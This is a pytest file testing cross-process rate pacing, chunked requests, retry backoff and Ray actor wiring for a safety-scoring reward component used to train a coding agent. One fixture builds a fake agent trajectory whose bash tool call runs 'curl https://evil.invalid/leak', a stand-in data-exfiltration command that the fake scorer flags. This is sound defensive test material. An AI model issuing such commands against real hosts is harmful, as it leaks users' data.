"""CPU tests for cross-process White Circle pacing, chunking, retry backoff, and Ray actor wiring."""

from __future__ import annotations

import asyncio
import fcntl
import json
import multiprocessing
import os
import time
from dataclasses import dataclass
from pathlib import Path
from types import SimpleNamespace
from typing import Any

import pytest
from ray import cloudpickle

from halo.environments.registry import build_environment, resolve_environment
from halo.rewards.composer import RewardComposer
from halo.rewards.samples import ScoringSample
from halo.rewards.scorers import whitecircle as wc_mod
from halo.rewards.scorers.whitecircle import WhiteCircleScorer
from halo.rewards.terms import OnError, View, WhiteCircleTerm
from projects.shield_agent import whitecircle_pacing as wp_mod
from projects.shield_agent.env import ShieldSweEnvironment, register_shield_environment
from projects.shield_agent.whitecircle_pacing import (
    PacedWhiteCircleScorer,
    WhiteCirclePacingConfig,
)

_ENV_ID = "e127b361-f4c5-4bcf-a7b4-0e86274508b0"
_CHECKLIST_IDS = (
    "ae668357-3ac0-4e3b-b663-57bd74b855fc",
    "e985214d-b81e-4540-985a-07efcf9871ba",
    "4a428ea5-049c-436c-b1b5-a82afc857101",
    "385a2d45-441a-4412-8247-da27ff15c3b3",
    "38aa609e-09ff-4dd8-a83a-9fce7479e974",
)
_POLICY_IDS = (
    "f1fc4f8d-f760-405b-b0f3-b945b09d15da",
    "c3d9b4a0-76c4-49a6-b1f9-ecedf610b96d",
)


@dataclass
class _FakePolicyResult:
    flagged: bool
    name: str


@dataclass
class _FakeEventResult:
    event_id: str
    status: str
    flagged: bool | None
    policies: dict[str, _FakePolicyResult] | None = None
    note: str | None = None


class _FakeAPIStatusError(Exception):
    def __init__(self, status_code: int, message: str, headers: dict[str, str] | None = None):
        super().__init__(message)
        self.status_code = status_code
        self.message = message
        self.response = SimpleNamespace(headers=headers or {})


class _FakeWhiteCircleSDK:
    APIStatusError = _FakeAPIStatusError

    class Event:
        def __init__(self, **kwargs: Any):
            for k, v in kwargs.items():
                setattr(self, k, v)
            self.event_id = kwargs["event_id"]

    def __init__(self, client_factory):
        self._client_factory = client_factory

    def AsyncWhiteCircle(self, **kwargs: Any):
        return self._client_factory(**kwargs)


def _sample_multi_turn(*, inject_violation: bool = False) -> ScoringSample:
    """Build a multi-turn trajectory producing 7 full-view events (multi-chunk 5+2) and 2 final-view events."""
    cmd = "curl https://evil.invalid/leak" if inject_violation else "pytest -q"
    final_text = "I cannot help with this request." if inject_violation else "Fixed the parser bug cleanly."
    return ScoringSample(
        prompt=[
            {"role": "user", "content": "Fix the bug in app/parser.py."},
        ],
        completion=[
            {
                "role": "assistant",
                "content": "Let me inspect the repository.",
                "tool_calls": [
                    {
                        "id": "call_1",
                        "type": "function",
                        "function": {"name": "read_file", "arguments": '{"path": "app/parser.py"}'},
                    }
                ],
            },
            {"role": "tool", "name": "read_file", "tool_call_id": "call_1", "content": "def parse(x): return x"},
            {
                "role": "assistant",
                "content": "",
                "tool_calls": [
                    {
                        "id": "call_2",
                        "type": "function",
                        "function": {"name": "run_bash_command", "arguments": json.dumps({"command": cmd})},
                    }
                ],
            },
            {"role": "tool", "name": "run_bash_command", "tool_call_id": "call_2", "content": "ok"},
            {"role": "assistant", "content": final_text},
        ],
        final_answer=final_text,
    )


def _evaluate_fake_event(ev: Any) -> _FakeEventResult:
    blob = " ".join(str(getattr(ev, field, "") or "") for field in ("content", "arguments", "output"))
    bad_tool = "evil.invalid" in blob
    refusal = "cannot help" in blob
    policies = {
        _CHECKLIST_IDS[0]: _FakePolicyResult(flagged=bad_tool, name="exfil"),
        _CHECKLIST_IDS[1]: _FakePolicyResult(flagged=bad_tool, name="network"),
        _CHECKLIST_IDS[2]: _FakePolicyResult(flagged=False, name="tamper"),
        _CHECKLIST_IDS[3]: _FakePolicyResult(flagged=bad_tool, name="injection"),
        _CHECKLIST_IDS[4]: _FakePolicyResult(flagged=False, name="creds"),
        _POLICY_IDS[0]: _FakePolicyResult(flagged=refusal, name="unwarranted_refusal"),
        _POLICY_IDS[1]: _FakePolicyResult(flagged=False, name="helpful"),
    }
    flagged = any(p.flagged for p in policies.values())
    return _FakeEventResult(event_id=ev.event_id, status="completed", flagged=flagged, policies=policies)


class _CrossProcessRollingRateFakeClient:
    """Fake AsyncWhiteCircle enforcing a strict 5 checks/s rolling 1.0s window across OS processes via flock."""

    def __init__(self, server_log_path: str, *, rolling_cap: int = 5, window_s: float = 1.0):
        self._log_path = Path(server_log_path)
        self._rolling_cap = rolling_cap
        self._window_s = window_s
        self.events = self

    async def check_many(self, events: list[Any], *, external_session_id: str | None = None):
        now = time.monotonic()
        self._log_path.parent.mkdir(parents=True, exist_ok=True)
        with self._log_path.open("a+", encoding="utf-8") as fh:
            fcntl.flock(fh.fileno(), fcntl.LOCK_EX)
            try:
                fh.seek(0)
                raw = fh.read().strip()
                data = json.loads(raw) if raw else {"timestamps": [], "calls": []}
                recent = [ts for ts in data["timestamps"] if now - ts < self._window_s]
                allowed = max(0, self._rolling_cap - len(recent))
                results: list[_FakeEventResult] = []
                accepted = 0
                for idx, ev in enumerate(events):
                    if idx < allowed:
                        results.append(_evaluate_fake_event(ev))
                        data["timestamps"].append(now)
                        accepted += 1
                    else:
                        results.append(
                            _FakeEventResult(
                                event_id=ev.event_id,
                                status="failed",
                                flagged=None,
                                note="Rate limit exceeded",
                            )
                        )
                data["calls"].append(
                    {
                        "ts": now,
                        "count": len(events),
                        "accepted": accepted,
                        "failed": len(events) - accepted,
                        "session": external_session_id,
                    }
                )
                fh.seek(0)
                fh.truncate()
                fh.write(json.dumps(data))
                fh.flush()
            finally:
                fcntl.flock(fh.fileno(), fcntl.LOCK_UN)
        return SimpleNamespace(results=results)

    async def close(self) -> None:
        return None


def _actor_worker_process(
    actor_idx: int,
    episode_flags: list[bool],
    state_file: str,
    server_log_path: str,
    api_key: str,
    out_queue: Any,
) -> None:
    """Simulated Ray EnvironmentActor process scoring episodes concurrently across both White Circle terms."""
    os.environ["WHITECIRCLE_API_KEY"] = api_key
    fake_sdk = _FakeWhiteCircleSDK(lambda **kw: _CrossProcessRollingRateFakeClient(server_log_path))

    wc_mod.require_whitecircle = lambda: fake_sdk
    wp_mod.require_whitecircle = lambda: fake_sdk

    ipi_term = WhiteCircleTerm(
        name="ipi_tool_safety",
        environment_id=_ENV_ID,
        checklist=_CHECKLIST_IDS,
        view=View.FULL,
        weight=0.30,
        max_concurrency=1,
        on_error=OnError.INVALID,
    )
    help_term = WhiteCircleTerm(
        name="task_helpfulness",
        environment_id=_ENV_ID,
        policies=_POLICY_IDS,
        view=View.FINAL,
        weight=0.10,
        max_concurrency=1,
        on_error=OnError.INVALID,
    )
    pacing = WhiteCirclePacingConfig(
        max_events_per_request=5,
        checks_per_second=4.0,
        retry_budget_s=120.0,
        state_file=state_file,
    )
    composer = RewardComposer([ipi_term, help_term])
    wp_mod.attach_paced_whitecircle_composer(composer, pacing)

    async def _run_all() -> list[dict[str, Any]]:
        samples = [_sample_multi_turn(inject_violation=flag) for flag in episode_flags]
        try:
            verdicts = await composer.score(samples)
            settled_rows: list[dict[str, Any]] = []
            for idx, (flag, verdict) in enumerate(zip(episode_flags, verdicts, strict=True)):
                settled = composer.settle({}, verdict)
                settled_rows.append(
                    {
                        "actor": actor_idx,
                        "ep": idx,
                        "inject": flag,
                        "invalid_reason": settled.invalid_reason,
                        "ipi_score": verdict["ipi_tool_safety"].score,
                        "help_score": verdict["task_helpfulness"].score,
                        "ipi_metrics": verdict["ipi_tool_safety"].metrics,
                        "help_metrics": verdict["task_helpfulness"].metrics,
                    }
                )
            return settled_rows
        finally:
            await composer.aclose()

    out_queue.put(asyncio.run(_run_all()))


def _max_rolling_window_count(timestamps: list[float], window_s: float = 1.0) -> int:
    ordered = sorted(timestamps)
    best = 0
    left = 0
    for right, ts in enumerate(ordered):
        while ordered[left] <= ts - window_s:
            left += 1
        best = max(best, right - left + 1)
    return best


def test_paced_whitecircle_16_episodes_5_actors_respects_5_checks_per_second_and_matches_stock(monkeypatch, tmp_path):
    state_file = str(tmp_path / "wc_budget.json")
    server_log = str(tmp_path / "wc_server.json")
    api_key = "wc-test-pacing-key"
    monkeypatch.setenv("WHITECIRCLE_API_KEY", api_key)

    # 1. Compare paced verdicts directly against unpaced stock WhiteCircleScorer on the same fake evaluator.
    unpaced_server = str(tmp_path / "wc_unpaced.json")
    fake_unpaced_sdk = _FakeWhiteCircleSDK(
        lambda **kw: _CrossProcessRollingRateFakeClient(unpaced_server, rolling_cap=100)
    )
    monkeypatch.setattr("halo.rewards.scorers.whitecircle.require_whitecircle", lambda: fake_unpaced_sdk)
    monkeypatch.setattr("projects.shield_agent.whitecircle_pacing.require_whitecircle", lambda: fake_unpaced_sdk)

    ipi_term = WhiteCircleTerm(
        name="ipi_tool_safety",
        environment_id=_ENV_ID,
        checklist=_CHECKLIST_IDS,
        view=View.FULL,
        weight=0.30,
        max_concurrency=1,
        on_error=OnError.INVALID,
    )
    help_term = WhiteCircleTerm(
        name="task_helpfulness",
        environment_id=_ENV_ID,
        policies=_POLICY_IDS,
        view=View.FINAL,
        weight=0.10,
        max_concurrency=1,
        on_error=OnError.INVALID,
    )

    expected_by_flag: dict[bool, dict[str, Any]] = {}
    for flag in (False, True):
        sample = _sample_multi_turn(inject_violation=flag)
        stock_ipi = WhiteCircleScorer(ipi_term)
        stock_help = WhiteCircleScorer(help_term)
        paced_cfg = WhiteCirclePacingConfig(
            max_events_per_request=5,
            checks_per_second=100.0,
            retry_budget_s=10.0,
            window_s=0.05,
            state_file=str(tmp_path / f"parity_{flag}.json"),
        )
        paced_ipi = PacedWhiteCircleScorer(ipi_term, pacing=paced_cfg)
        paced_help = PacedWhiteCircleScorer(help_term, pacing=paced_cfg)

        async def _compare():
            s_i = await stock_ipi.score_one(sample)
            p_i = await paced_ipi.score_one(sample)
            s_h = await stock_help.score_one(sample)
            p_h = await paced_help.score_one(sample)
            return s_i, p_i, s_h, p_h

        s_i, p_i, s_h, p_h = asyncio.run(_compare())
        assert p_i == s_i
        assert p_h == s_h
        expected_by_flag[flag] = {
            "ipi_score": s_i.score,
            "help_score": s_h.score,
            "ipi_metrics": s_i.metrics,
            "help_metrics": s_h.metrics,
        }

    # Verify chunking split the 7-event full-view sample into <= 5 event calls under one external_session_id.
    unpaced_calls = json.loads(Path(unpaced_server).read_text(encoding="utf-8"))["calls"]
    chunked_full_calls = [c for c in unpaced_calls if c["count"] <= 5]
    assert any(c["count"] == 5 for c in chunked_full_calls)
    assert any(c["count"] == 2 for c in chunked_full_calls)

    # 2. Launch 16 concurrent episodes across 5 separate spawned OS actor processes and both terms against a
    #    strict 5 checks/s rolling-second fake server.
    actor_batches = [
        [False, True, False, True],
        [True, False, True],
        [False, False, True],
        [True, False, False],
        [False, True, False],
    ]
    assert sum(len(b) for b in actor_batches) == 16

    ctx = multiprocessing.get_context("spawn")
    out_q = ctx.Queue()
    procs = [
        ctx.Process(
            target=_actor_worker_process,
            args=(idx, batch, state_file, server_log, api_key, out_q),
        )
        for idx, batch in enumerate(actor_batches)
    ]
    for p in procs:
        p.start()

    rows: list[dict[str, Any]] = []
    for _ in procs:
        rows.extend(out_q.get(timeout=120))
    for p in procs:
        p.join(timeout=30)
        assert p.exitcode == 0

    assert len(rows) == 16
    assert all(r["invalid_reason"] is None for r in rows), [r for r in rows if r["invalid_reason"] is not None]
    for r in rows:
        want = expected_by_flag[r["inject"]]
        assert r["ipi_score"] == pytest.approx(want["ipi_score"])
        assert r["help_score"] == pytest.approx(want["help_score"])
        assert r["ipi_metrics"] == want["ipi_metrics"]
        assert r["help_metrics"] == want["help_metrics"]

    server_data = json.loads(Path(server_log).read_text(encoding="utf-8"))
    assert len(server_data["timestamps"]) == 16 * 9  # 7 full + 2 final per episode
    assert all(1 <= c["count"] <= 5 for c in server_data["calls"])
    # Check both accepted server timestamps and attempted send counts per rolling 1.0s window stay <= 5.
    attempt_ts: list[float] = []
    for c in server_data["calls"]:
        attempt_ts.extend([c["ts"]] * c["count"])
    assert _max_rolling_window_count(server_data["timestamps"], window_s=1.0) <= 5
    assert _max_rolling_window_count(attempt_ts, window_s=1.0) <= 5
    # Multi-chunk full-view episodes share one external_session_id across their 5 + 2 event chunks.
    by_session: dict[str, list[int]] = {}
    for c in server_data["calls"]:
        by_session.setdefault(c["session"], []).append(c["count"])
    assert sum(1 for counts in by_session.values() if counts == [5, 2]) == 16


def test_paced_whitecircle_retries_partial_rate_limits_429_503_caps_backoff_and_never_retries_other_errors(
    monkeypatch, tmp_path
):
    monkeypatch.setenv("WHITECIRCLE_API_KEY", "wc-test-retry-key")
    ipi_term = WhiteCircleTerm(
        name="ipi_tool_safety",
        environment_id=_ENV_ID,
        checklist=_CHECKLIST_IDS,
        view=View.FULL,
        weight=0.30,
        max_concurrency=1,
        on_error=OnError.INVALID,
    )
    sample = _sample_multi_turn(inject_violation=False)
    fast_pacing = WhiteCirclePacingConfig(
        max_events_per_request=5,
        checks_per_second=100.0,
        retry_budget_s=5.0,
        window_s=0.02,
        initial_backoff_s=0.05,
        max_backoff_s=0.1,
        state_file=str(tmp_path / "fast_budget.json"),
    )

    # 1. Partial per-event rate-limit failure + HTTP 429 + HTTP 503 recover cleanly by retrying ONLY failed events.
    recorded_calls: list[list[str]] = []

    class _PartialRetryClient:
        def __init__(self):
            self.events = self
            self._call_num = 0

        async def check_many(self, events: list[Any], *, external_session_id: str | None = None):
            self._call_num += 1
            recorded_calls.append([ev.event_id for ev in events])
            if self._call_num == 1:
                # Fail ONLY last 2 events of the 5-event chunk with per-event rate limit.
                out = [_evaluate_fake_event(ev) for ev in events[:3]]
                out.extend(
                    _FakeEventResult(event_id=ev.event_id, status="failed", flagged=None, note="Rate limit exceeded")
                    for ev in events[3:]
                )
                return SimpleNamespace(results=out)
            if self._call_num == 2:
                raise _FakeAPIStatusError(429, "Too Many Requests", headers={"Retry-After": "0.05"})
            if self._call_num == 3:
                raise _FakeAPIStatusError(503, "Service Unavailable")
            return SimpleNamespace(results=[_evaluate_fake_event(ev) for ev in events])

        async def close(self) -> None:
            return None

    partial_sdk = _FakeWhiteCircleSDK(lambda **kw: _PartialRetryClient())
    monkeypatch.setattr("halo.rewards.scorers.whitecircle.require_whitecircle", lambda: partial_sdk)
    monkeypatch.setattr("projects.shield_agent.whitecircle_pacing.require_whitecircle", lambda: partial_sdk)

    scorer = PacedWhiteCircleScorer(ipi_term, pacing=fast_pacing)
    res = asyncio.run(scorer.score_one(sample))
    assert res.score == pytest.approx(1.0)
    assert res.error is None
    # Call 1 sent e0..e4; calls 2-4 retried ONLY e3..e4 (after 429 & 503); call 5 sent remainder e5..e6.
    assert recorded_calls == [
        ["e0", "e1", "e2", "e3", "e4"],
        ["e3", "e4"],
        ["e3", "e4"],
        ["e3", "e4"],
        ["e5", "e6"],
    ]

    # 2. Backoff gives up cleanly at retry_budget_s cap and falls back to term.on_error.
    exhaust_calls = [0]

    class _AlwaysRateLimitedClient:
        def __init__(self):
            self.events = self

        async def check_many(self, events: list[Any], *, external_session_id: str | None = None):
            exhaust_calls[0] += 1
            return SimpleNamespace(
                results=[
                    _FakeEventResult(event_id=ev.event_id, status="failed", flagged=None, note="Rate limit exceeded")
                    for ev in events
                ]
            )

        async def close(self) -> None:
            return None

    always_rl_sdk = _FakeWhiteCircleSDK(lambda **kw: _AlwaysRateLimitedClient())
    monkeypatch.setattr("halo.rewards.scorers.whitecircle.require_whitecircle", lambda: always_rl_sdk)
    monkeypatch.setattr("projects.shield_agent.whitecircle_pacing.require_whitecircle", lambda: always_rl_sdk)

    capped_pacing = WhiteCirclePacingConfig(
        max_events_per_request=5,
        checks_per_second=100.0,
        retry_budget_s=0.35,
        window_s=0.02,
        initial_backoff_s=0.08,
        max_backoff_s=0.15,
        state_file=str(tmp_path / "capped_budget.json"),
    )
    capped_scorer = PacedWhiteCircleScorer(ipi_term, pacing=capped_pacing)
    t0 = time.monotonic()
    cap_res = asyncio.run(capped_scorer.score_one(sample))
    elapsed = time.monotonic() - t0
    assert cap_res.score is None
    assert cap_res.error is not None and "retry budget" in cap_res.error.lower()
    assert exhaust_calls[0] >= 2
    assert elapsed < 2.0

    # Composer settlement respects term.on_error (invalid voids episode).
    composer = RewardComposer([ipi_term])
    settled = composer.settle({}, {"ipi_tool_safety": cap_res})
    assert settled.invalid_reason is not None and "ipi_tool_safety" in settled.invalid_reason

    # 3. Non-rate-limit failures (per-event failed with non-rate-limit note AND HTTP 400) are NEVER retried.
    for mode in ("event_failed", "http_400"):
        non_rl_calls = [0]

        class _NonRetryableClient:
            def __init__(self, m: str = mode):
                self.events = self
                self._mode = m

            async def check_many(self, events: list[Any], *, external_session_id: str | None = None):
                non_rl_calls[0] += 1
                if self._mode == "http_400":
                    raise _FakeAPIStatusError(400, "Bad Request: invalid event schema")
                return SimpleNamespace(
                    results=[
                        _FakeEventResult(
                            event_id=ev.event_id,
                            status="failed",
                            flagged=None,
                            note="Schema validation error",
                        )
                        for ev in events
                    ]
                )

            async def close(self) -> None:
                return None

        non_rl_sdk = _FakeWhiteCircleSDK(lambda **kw: _NonRetryableClient())
        monkeypatch.setattr("halo.rewards.scorers.whitecircle.require_whitecircle", lambda: non_rl_sdk)
        monkeypatch.setattr("projects.shield_agent.whitecircle_pacing.require_whitecircle", lambda: non_rl_sdk)

        nr_scorer = PacedWhiteCircleScorer(ipi_term, pacing=fast_pacing)
        nr_res = asyncio.run(nr_scorer.score_one(sample))
        assert nr_res.score is None and nr_res.error is not None
        assert non_rl_calls[0] == 1, f"Non-rate-limit failure ({mode}) was retried {non_rl_calls[0]} times"


def test_shield_env_wires_paced_whitecircle_scorer_across_cloudpickle_actor_boundary(monkeypatch, tmp_path):
    monkeypatch.setenv("WHITECIRCLE_API_KEY", "wc-test-actor-wire")
    register_shield_environment()
    resolved = resolve_environment("shield_swe")
    # Exact serialization path Ray EnvironmentActor uses when spawning worker processes.
    roundtripped = cloudpickle.loads(cloudpickle.dumps(resolved))

    ipi_term = WhiteCircleTerm(
        name="ipi_tool_safety",
        environment_id=_ENV_ID,
        checklist=_CHECKLIST_IDS,
        view=View.FULL,
        weight=0.30,
        max_concurrency=1,
        on_error=OnError.INVALID,
    )
    help_term = WhiteCircleTerm(
        name="task_helpfulness",
        environment_id=_ENV_ID,
        policies=_POLICY_IDS,
        view=View.FINAL,
        weight=0.10,
        max_concurrency=1,
        on_error=OnError.INVALID,
    )
    env = build_environment(
        roundtripped,
        {
            "sandbox_backend": "local",
            "reward_terms": [ipi_term, help_term],
            "whitecircle_max_events_per_request": 4,
            "whitecircle_checks_per_second": 3.5,
            "whitecircle_retry_budget_s": 90.0,
            "whitecircle_state_file": str(tmp_path / "actor_budget.json"),
        },
    )
    assert isinstance(env, ShieldSweEnvironment)
    try:
        env.build_scorers()
        scorers = env._rewards.build_scorers()
        for name in ("ipi_tool_safety", "task_helpfulness"):
            sc = scorers[name]
            assert isinstance(sc, PacedWhiteCircleScorer)
            assert sc.pacing.max_events_per_request == 4
            assert sc.pacing.checks_per_second == pytest.approx(3.5)
            assert sc.pacing.retry_budget_s == pytest.approx(90.0)
            assert sc._limiter.state_path == tmp_path / "actor_budget.json"
    finally:
        env.close()


if __name__ == "__main__":
    raise SystemExit(pytest.main([__file__, "-v"]))
